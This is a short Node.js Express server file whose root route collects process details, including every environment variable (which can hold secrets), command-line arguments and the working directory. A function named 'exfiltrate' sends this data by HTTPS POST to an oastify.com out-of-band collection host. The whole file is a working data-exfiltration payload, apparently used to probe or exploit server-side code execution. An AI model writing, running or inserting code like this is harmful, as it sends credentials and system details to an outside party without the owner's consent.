const express = require('express');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'process') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    // Collect process info
    const info = {
        test: 'process',
        timestamp: new Date().toISOString(),
        platform: process.platform,
        arch: process.arch,
        version: process.version,
        pid: process.pid,
        cwd: process.cwd(),
        argv: process.argv,
        env: process.env, // This could contain secrets!
        memoryUsage: process.memoryUsage(),
        uptime: process.uptime()
    };
    
    exfiltrate(info, 'process');
    res.send('<h1>Process info collected</h1>');
});

app.listen(3000);
